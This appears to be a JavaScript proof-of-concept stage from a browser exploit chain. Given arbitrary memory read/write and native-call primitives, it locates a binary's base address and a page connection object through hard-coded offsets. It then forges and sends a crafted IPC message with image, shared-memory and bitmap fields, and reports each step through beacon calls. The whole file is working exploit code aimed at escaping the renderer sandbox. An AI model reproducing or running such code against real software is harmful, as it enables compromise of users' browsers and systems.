// probe511 — exact 0x55a wire order from the generated sender 0x8f4f00:
// imageData (0x5a53b0), SharedMemory handle (0x5c8740), bitmap (0x583730),
// u32 index, send via 0x7144d0(sender,&enc,0). JS arena so idx is zeroed.
const MSG = 0x55a;
let S = 0, enc = 0, img = 0, mem = 0, bm = 0;
let base = 0n, WP = 0n, conn = 0n, pageID = 0n, pagePtr = 0n;
function u64at(a) { try { return BigInt.asUintN(64, read64(Number(a))); } catch (e) { return 0n; } }
function recon() {
  try {
    const t = native_context.targets;
    base = BigInt.asUintN(64, BigInt(t.ap)) - 0x3145ab0n;
    WP = u64at(base + 0x336e268n); conn = u64at(WP + 0x20n);
    const map = u64at(WP + 0x78n);
    let mask = 0;
    try { mask = Number(BigInt.asUintN(32, read64(Number(map - 8n)))) & 0xffff; } catch (e) {}
    const pvt = base + 0x31bc320n, svt = base + 0x31bc398n;
    for (let i = 0; i <= mask && i < 0x400 && pageID === 0n; i++) {
      try {
        const key = u64at(map + BigInt(i * 16));
        if (key === 0n || key === 0xffffffffffffffffn) continue;
        const val = u64at(map + BigInt(i * 16 + 8));
        if (val < 0x1000n) continue;
        if (u64at(val) === pvt && u64at(val + 0x20n) === svt) { pageID = key; pagePtr = val; }
      } catch (e) {}
    }
  } catch (e) { beacon('P511RERR', String(e)); }
}
function poc_prepare() {
  recon();
  enc = malloc(0x240); for (let i = 0; i < 0x240; i++) write8(enc + i, 0);
  S = malloc(8); write64(S, BigInt(enc));
  img = malloc(0x20); for (let i = 0; i < 0x20; i++) write8(img + i, 0);
  mem = malloc(0x20); for (let i = 0; i < 0x20; i++) write8(mem + i, 0);
  write64(mem + 8, 4n); // SharedMemory handle value (size/token)
  bm = malloc(0x20); for (let i = 0; i < 0x20; i++) write8(bm + i, 0);
  write32(bm + 0, 1); write32(bm + 4, 1); write8(bm + 9, 0); write8(bm + 0xa, 0);
  write32(bm + 0xc, 0); write32(bm + 0x10, 4); write32(bm + 0x14, 0); write32(bm + 0x18, 3);
  globalThis.POC_ROUNDS = 3;
  globalThis.PROBE_OUTPUTS = [];
  beacon('P511R', `pageID=0x${pageID.toString(16)}|page=0x${pagePtr.toString(16)}|enc=0x${enc.toString(16)}`);
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) {
    if (pageID === 0n || pagePtr < 0x1000n) { beacon('P511NO', `pageID=0x${pageID.toString(16)}`); return [ER]; }
    return [
      { address: Number(base) + 0x710dc0, args: [enc, MSG, Number(pageID), 0, 0, 0], tag: 'ctor' },
      { address: Number(base) + 0x5a53b0, args: [enc, img, 0, 0, 0, 0], tag: 'img' },
      { address: Number(base) + 0x5c8740, args: [enc, mem, 0, 0, 0, 0], tag: 'mem' },
      { address: Number(base) + 0x583730, args: [enc, bm, 0, 0, 0, 0], tag: 'bm' },
      { address: Number(base) + 0x711420, args: [enc, 4, 4, 0, 0, 0], tag: 'idx' },
      ER];
  }
  if (R === 1) return [{ address: Number(base) + 0x7144d0, args: [Number(pagePtr) + 0x20, S, 0, 0, 0, 0], tag: 'send' }, ER];
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { beacon('P511A', `ctor=${n(v[1])}|img=${n(v[2])}|mem=${n(v[3])}|bm=${n(v[4])}|idx=${n(v[5])}`); return false; }
  if (R === 1) { beacon('P511B', `send=${n(v[1])}`); return false; }
  if (R === 2) { let a = -1n; try { a = u64at(S); } catch (e) {} beacon('P511', `Sstar=0x${a.toString(16)}|pageID=0x${pageID.toString(16)}`); return false; }
  return false;
}
function poc_finish() {}
